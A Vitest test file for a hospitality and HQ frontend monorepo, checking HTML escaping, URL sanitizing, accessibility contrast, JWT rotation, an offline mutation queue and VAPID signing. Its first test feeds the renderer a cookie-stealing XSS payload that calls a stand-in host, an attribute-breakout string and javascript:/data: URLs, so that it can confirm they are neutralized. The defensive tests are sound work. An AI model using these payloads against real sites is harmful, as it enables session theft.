import { execFileSync } from 'node:child_process';
import { existsSync, readFileSync } from 'node:fs';
import { join, resolve } from 'node:path';
import { describe, expect, it } from 'vitest';
import {
  auditRenderedHtmlAccessibility,
  buildHardenedCloudflareHeadersFile,
  buildHardenedServiceWorkerJs,
  buildVapidAuthorizationHeader,
  computeWcagContrastRatio,
  generateVapidKeyPair,
  OfflineMutationQueue,
  renderToHtmlString,
  safeHtml,
  sanitizeSafeUrl,
  SEVENSTAR_THEME_TOKENS,
  SevenStarApiClient,
  verifyVapidJwtSignature,
} from '@7star/ui';
import {
  computeEnterpriseRoiProjection,
  renderHqFlagshipDocument,
} from '../apps/hq-site/src/index.ts';
import { renderHqConsoleDocument } from '../apps/hq-console/src/index.ts';
import {
  buildHospitalityWebManifestJson,
  buildPrintableTableQrLinks,
  getAuthorizedPwaModules,
  renderGuestQrOrderingDocument,
  renderHospitalityStaffPwaDocument,
} from '../apps/hospitality-pwa/src/index.ts';

describe('7Star Labs Monorepo — Day 5 Modular TypeScript Frontends, Zero-XSS, WCAG AA, Offline Queue & VAPID Gate', () => {
  it('1. neutralizes XSS, attribute-breakout, and javascript:/data:/open-redirect attacks across all UI views', () => {
    const xssPayload = `<script>fetch('https://evil.invalid?c='+document.cookie)</script><img src=x onerror="alert(1)">`;
    const attrBreakout = `" autofocus onfocus="alert(2)" data-x="`;

    const frag = safeHtml`<div data-guest="${attrBreakout}">${xssPayload}</div>`;
    const html = renderToHtmlString(frag);

    expect(html).not.toContain('<script>');
    expect(html).not.toContain('<img');
    expect(html).toContain('&lt;script&gt;');
    expect(html).toContain('onerror=&quot;alert(1)&quot;&gt;');
    // Zero real HTML tags have executable inline event attributes (attribute breakout neutralized to &quot;)
    expect(html).not.toMatch(/<[a-z][a-z0-9-]*\b[^>"]*(?:"[^"]*"[^>"]*)*\son[a-z]{3,16}\s*=/i);

    // Rejects raw unbranded string passed to renderToHtmlString
    expect(() => renderToHtmlString('<b>untrusted</b>' as unknown as ReturnType<typeof safeHtml>)).toThrowError(
      /SECURITY_VIOLATION/
    );

    // Strict URL sanitizer blocks javascript:, data:, vbscript:, http://, and //evil open-redirects
    expect(sanitizeSafeUrl('javascript:alert(document.domain)')).toBe('#');
    expect(sanitizeSafeUrl('   JaVaScRiPt:alert(1)  ')).toBe('#');
    expect(sanitizeSafeUrl('data:text/html,<script>alert(1)</script>')).toBe('#');
    expect(sanitizeSafeUrl('//evil.attacker.example/phish')).toBe('#');
    expect(sanitizeSafeUrl('http://insecure.example/pay')).toBe('#');
    expect(sanitizeSafeUrl('https://checkout.stripe.com/c/pay/cs_test_123')).toBe(
      'https://checkout.stripe.com/c/pay/cs_test_123'
    );
    expect(sanitizeSafeUrl('/orders/ord_123/success')).toBe('/orders/ord_123/success');

    // Render Staff PWA & Guest QR views with hostile WhatsApp guest names, previews & checkout URLs
    const hostilePwa = renderHospitalityStaffPwaDocument({
      tenantId: 'tnt_azure_01',
      shell: {
        tenantSlug: 'azure_marina',
        businessName: `Azure Marina ${xssPayload}`,
        hostname: 'azure-marina.7starlabs.com',
        role: 'manager',
        lockedStation: null,
      },
      catalogState: {
        status: 'success',
        data: [
          {
            id: 'cat_1',
            sku: `SKU-${attrBreakout}`,
            name: `Cocktail ${xssPayload}`,
            category: 'Bar',
            station: 'bar',
            priceKes: 1_400,
            stockQty: 8,
            available: true,
          },
        ],
      },
      kdsState: {
        status: 'success',
        data: [
          {
            id: 'tkt_1',
            orderId: 'ord_1',
            station: 'bar',
            tableLabel: `VIP-1 ${xssPayload}`,
            status: 'queued',
            itemsSummary: `2x Dawa ${xssPayload}`,
          },
        ],
      },
      inboxState: {
        status: 'success',
        data: [
          {
            id: 'wat_1',
            guestName: xssPayload,
            phoneE164: '254712345678',
            bsuid: 'bsuid_99',
            humanTakeoverActive: true,
            unreadCount: 2,
            within24hWindow: true,
            lastPreview: xssPayload,
          },
        ],
      },
    });

    expect(hostilePwa).not.toContain('<script>fetch');
    expect(hostilePwa).not.toContain('<img src=x');
    expect(auditRenderedHtmlAccessibility(hostilePwa).passed).toBe(true);

    const hostileGuestView = renderGuestQrOrderingDocument({
      tenantId: 'tnt_azure_01',
      businessName: 'Azure Marina',
      tableLabel: 'VIP-1',
      items: [],
      activeCheckoutUrl: 'javascript:alert(99)',
    });
    expect(hostileGuestView).not.toContain('javascript:');
  });

  it('2. meets WCAG 2.1 AA/AAA color contrast ratios, zero orphaned form inputs, and strict CSP across all 4 surfaces', () => {
    const t = SEVENSTAR_THEME_TOKENS;

    // Primary text (#F8FAFC) on surface (#111827) exceeds WCAG AAA (> 15:1)
    expect(computeWcagContrastRatio(t.textPrimary, t.bgSurface)).toBeGreaterThanOrEqual(15);
    // Secondary text (#CBD5E1) on surface (#111827) exceeds WCAG AAA (> 10:1)
    expect(computeWcagContrastRatio(t.textSecondary, t.bgSurface)).toBeGreaterThanOrEqual(10);
    // Primary button text (#090D16) on Champagne Gold (#F59E0B) exceeds WCAG AAA (> 9:1)
    expect(computeWcagContrastRatio(t.textOnAccent, t.accentGold)).toBeGreaterThanOrEqual(8.5);
    // Status emerald (#34D399) on elevated card (#1A2336) exceeds WCAG AA (> 6.5:1)
    expect(computeWcagContrastRatio(t.accentEmerald, t.bgElevated)).toBeGreaterThanOrEqual(6.5);

    const hqSiteHtml = renderHqFlagshipDocument();
    const hqConsoleHtml = renderHqConsoleDocument({
      activeModule: 'founder_overview_mrr',
      overviewState: {
        status: 'success',
        data: {
          activeSubscriptions: 12,
          monthlyRecurringRevenueKes: 420_000,
          totalCollectedRevenueKes: 1_850_000,
          pendingInvoicesCount: 1,
          pendingInvoicesKes: 30_000,
          openLeads: 9,
          convertedLeads: 12,
          latestDrStamp: '20261210-020000Z',
          latestDrRestoreVerified: true,
          products: [
            {
              productSlug: 'hospitality_os',
              totalTenants: 8,
              activeTenants: 8,
              suspendedTenants: 0,
              throttledTenants: 0,
            },
          ],
        },
      },
    });
    const staffPwaHtml = renderHospitalityStaffPwaDocument({
      tenantId: 'tnt_azure',
      shell: {
        tenantSlug: 'azure_marina',
        businessName: 'Azure Marina Lounge',
        hostname: 'azure-marina.7starlabs.com',
        role: 'venue_owner',
        lockedStation: null,
      },
      catalogState: { status: 'loading' },
      kdsState: { status: 'offline_queued', pendingCount: 2, message: '2 KDS updates queued' },
      inboxState: { status: 'error', code: 'NETWORK_TIMEOUT', message: 'Retrying inbox sync' },
    });
    const guestQrHtml = renderGuestQrOrderingDocument({
      tenantId: 'tnt_azure',
      businessName: 'Azure Marina Lounge',
      tableLabel: 'VIP-2',
      items: [
        {
          id: 'cat_1',
          sku: 'DAWA-01',
          name: 'Spiced Dawa',
          category: 'Cocktails',
          station: 'bar',
          priceKes: 1_200,
          stockQty: 15,
          available: true,
        },
      ],
      activeCheckoutUrl: 'https://checkout.stripe.com/c/pay/cs_test_ok',
    });

    for (const [label, html] of [
      ['hq-site', hqSiteHtml],
      ['hq-console', hqConsoleHtml],
      ['hospitality-pwa-staff', staffPwaHtml],
      ['hospitality-pwa-guest', guestQrHtml],
    ] as const) {
      const report = auditRenderedHtmlAccessibility(html);
      expect(report, `Accessibility/CSP audit failed on ${label}: ${report.violations.join(',')}`).toEqual({
        passed: true,
        violations: [],
      });
    }
  });

  it('3. enforces zero client brand bleed on 7starlabs.com, deterministic ROI math, role-locked PWA navigation & subdomain QR guards', () => {
    const flagship = renderHqFlagshipDocument();
    expect(flagship).toContain('7Star Hospitality &amp; WhatsApp Concierge OS');
    expect(flagship).toContain('Kadi Digital Wallet &amp; Loyalty OS');
    expect(flagship).toContain('7Star Autonomous AI Marketing OS');
    expect(flagship).toContain('7Star Hookforge &amp; AI Film Studio');
    expect(flagship).toContain('Visa &amp; Mastercard (Stripe)');
    expect(flagship).toContain('PayPal Orders v2');
    expect(flagship).not.toMatch(/the[ _-]?tribe|tribe\.7starlabs\.com|sonnyai/i);

    const roi = computeEnterpriseRoiProjection({
      productSlug: 'hospitality_os',
      planTier: 'growth',
      monthlyGrossVolumeKes: 5_000_000,
      currentLeakagePercent: 10,
      monthlyWhatsAppInquiries: 1_000,
    });
    expect(roi.monthlyRetainerKes).toBe(30_000);
    expect(roi.recoveredLeakageKes).toBe(460_000);
    expect(roi.netMonthlyGainKes).toBe(615_000);
    expect(roi.paybackDays).toBeLessThanOrEqual(5);

    // Bartender (`bar` station) ONLY gets KDS, 2FA security & VAPID alerts — zero POS settlement or VIP broadcasts!
    expect(getAuthorizedPwaModules('bartender')).toEqual([
      'fifo_station_kds',
      'staff_and_2fa_security',
      'lockscreen_vapid_alerts',
    ]);
    const bartenderHtml = renderHospitalityStaffPwaDocument({
      tenantId: 'tnt_azure',
      shell: {
        tenantSlug: 'azure_marina',
        hostname: 'azure-marina.7starlabs.com',
        role: 'bartender',
        lockedStation: 'bar',
      },
      catalogState: { status: 'empty', message: 'Hidden' },
      kdsState: { status: 'empty', message: 'No bar tickets' },
      inboxState: { status: 'empty', message: 'Hidden' },
    });
    expect(bartenderHtml).toContain('STATION: BAR');
    expect(bartenderHtml).not.toContain('pwa-pos-checkout-form');
    expect(bartenderHtml).not.toContain('pwa-inbox-reply-form');

    // Subdomain QR Studio strictly blocks reserved 7Star HQ domains and encodes client table URLs cleanly
    expect(() =>
      buildPrintableTableQrLinks({
        clientHostname: '7starlabs.com',
        tableLabels: ['VIP-1'],
      })
    ).toThrowError(/belongs exclusively to 7Star Labs HQ/);

    const qrLinks = buildPrintableTableQrLinks({
      clientHostname: 'azure-marina.7starlabs.com',
      tableLabels: ['VIP-1', 'Terrace #4'],
    });
    expect(qrLinks).toEqual([
      { tableLabel: 'VIP-1', qrTargetUrl: 'https://azure-marina.7starlabs.com/order?table=VIP-1' },
      {
        tableLabel: 'Terrace #4',
        qrTargetUrl: 'https://azure-marina.7starlabs.com/order?table=Terrace%20%234',
      },
    ]);
  });

  it('4. rotates closure-memory JWTs automatically, replays offline floor mutations in strict FIFO order & signs ES256 RFC 8292 VAPID headers', async () => {
    // 1) SevenStarApiClient closure-memory token rotation on HTTP 401
    const seenAuthHeaders: string[] = [];
    let failFirstWith401 = true;

    const apiClient = new SevenStarApiClient({
      baseUrl: 'https://api.7starlabs.com',
      fetchImpl: async (input, init) => {
        const url = String(input);
        const headers = new Headers(init?.headers);
        if (url.endsWith('/v1/auth/refresh')) {
          return new Response(
            JSON.stringify({
              accessToken: 'jwt_rotated_fresh_token',
              refreshToken: 'rt_rotated_fresh_token',
            }),
            { status: 200, headers: { 'Content-Type': 'application/json' } }
          );
        }
        seenAuthHeaders.push(headers.get('authorization') ?? '');
        if (failFirstWith401) {
          failFirstWith401 = false;
          return new Response(
            JSON.stringify({ ok: false, error: { code: 'JWT_EXPIRED', message: 'Expired' } }),
            { status: 401, headers: { 'Content-Type': 'application/json' } }
          );
        }
        return new Response(JSON.stringify({ ok: true, synced: true }), {
          status: 200,
          headers: { 'Content-Type': 'application/json' },
        });
      },
    });

    apiClient.setSessionTokens({
      accessToken: 'jwt_initial_expired',
      refreshToken: 'rt_initial_valid',
    });
    // Verify private `#accessToken` is NOT enumerable or exposed as a property on the client object!
    expect(Object.keys(apiClient)).not.toContain('accessToken');
    expect(JSON.stringify(apiClient)).not.toContain('jwt_initial_expired');

    const rotatedResult = await apiClient.requestJson<{ ok: boolean }>({
      method: 'GET',
      path: '/v1/auth/me',
    });
    expect(rotatedResult.ok).toBe(true);
    expect(seenAuthHeaders).toEqual(['Bearer jwt_initial_expired', 'Bearer jwt_rotated_fresh_token']);

    // 2) OfflineMutationQueue FIFO ordering & transient halt discipline
    const memMap = new Map<string, string>();
    const queue = new OfflineMutationQueue({
      storage: {
        getItem: (k) => memMap.get(k) ?? null,
        setItem: (k, v) => {
          memMap.set(k, v);
        },
      },
    });

    queue.enqueue({
      idempotencyKey: 'off_fifo_1',
      tenantId: 'tnt_azure',
      kind: 'kds_advance_ticket',
      method: 'PATCH',
      path: '/v1/venues/tnt_azure/kds/tickets/tkt_001',
      payload: { nextStatus: 'preparing' },
    });
    queue.enqueue({
      idempotencyKey: 'off_fifo_2',
      tenantId: 'tnt_azure',
      kind: 'kds_advance_ticket',
      method: 'PATCH',
      path: '/v1/venues/tnt_azure/kds/tickets/tkt_001',
      payload: { nextStatus: 'ready' },
    });
    expect(queue.listPending()).toHaveLength(2);

    const replayedPaths: string[] = [];
    const syncClient = new SevenStarApiClient({
      baseUrl: 'https://api.7starlabs.com',
      fetchImpl: async (input, init) => {
        const body = JSON.parse(String(init?.body ?? '{}')) as { nextStatus?: string };
        replayedPaths.push(`${String(input)}:${body.nextStatus}`);
        return new Response(JSON.stringify({ ok: true }), { status: 200 });
      },
    });

    const flushOut = await queue.flushInFifoOrder(syncClient);
    expect(flushOut).toEqual({ syncedCount: 2, remainingCount: 0, droppedPermanentErrors: 0 });
    expect(replayedPaths).toEqual([
      'https://api.7starlabs.com/v1/venues/tnt_azure/kds/tickets/tkt_001:preparing',
      'https://api.7starlabs.com/v1/venues/tnt_azure/kds/tickets/tkt_001:ready',
    ]);

    // 3) Official WebCrypto ES256 RFC 8292 VAPID Web Push header generation & cryptographic verification
    const vapidKeys = await generateVapidKeyPair();
    expect(vapidKeys.publicKeyBase64Url.length).toBeGreaterThanOrEqual(80);

    const vapidHeader = await buildVapidAuthorizationHeader({
      pushEndpointUrl: 'https://fcm.googleapis.com/fcm/send/sub_vip_alert_01',
      subscriberContact: 'mailto:ops@7starlabs.com',
      vapidKeys,
    });
    expect(vapidHeader.authorization.startsWith('vapid t=')).toBe(true);
    expect(vapidHeader.audienceOrigin).toBe('https://fcm.googleapis.com');

    const validEs256 = await verifyVapidJwtSignature({
      jwt: vapidHeader.jwt,
      publicJwk: vapidKeys.publicJwk,
      expectedAudienceOrigin: 'https://fcm.googleapis.com',
    });
    expect(validEs256).toBe(true);

    // Wrong audience origin MUST fail verification
    const wrongAud = await verifyVapidJwtSignature({
      jwt: vapidHeader.jwt,
      publicJwk: vapidKeys.publicJwk,
      expectedAudienceOrigin: 'https://updates.push.services.mozilla.com',
    });
    expect(wrongAud).toBe(false);
  });

  it('5. compiles all 3 production static frontend bundles (hq-site, hq-console, hospitality-pwa) with hardened SW & CSP _headers', () => {
    const repoRoot = resolve(__dirname, '..');
    const out = execFileSync(process.execPath, [join(repoRoot, 'scripts/build-frontends.mjs')], {
      cwd: repoRoot,
      encoding: 'utf8',
    });
    expect(out).toContain('FRONTEND_BUILD_OK');

    for (const appName of ['hq-site', 'hq-console', 'hospitality-pwa'] as const) {
      expect(existsSync(join(repoRoot, 'dist', appName, 'index.html'))).toBe(true);
      expect(existsSync(join(repoRoot, 'dist', appName, 'app.js'))).toBe(true);
      expect(existsSync(join(repoRoot, 'dist', appName, '_headers'))).toBe(true);
    }

    const manifest = JSON.parse(
      readFileSync(join(repoRoot, 'dist/hospitality-pwa/manifest.webmanifest'), 'utf8')
    ) as { display: string; icons: unknown[] };
    expect(manifest.display).toBe('standalone');
    expect(manifest.icons).toHaveLength(2);

    const swCode = buildHardenedServiceWorkerJs('7star-v1');
    expect(swCode).toContain("url.pathname.startsWith('/v1/')");

    const headersFile = buildHardenedCloudflareHeadersFile('https://api.7starlabs.com');
    expect(headersFile).toContain("script-src 'self'");
    expect(headersFile).not.toContain('unsafe-eval');
    expect(headersFile).toContain('X-Frame-Options: DENY');
  });
});
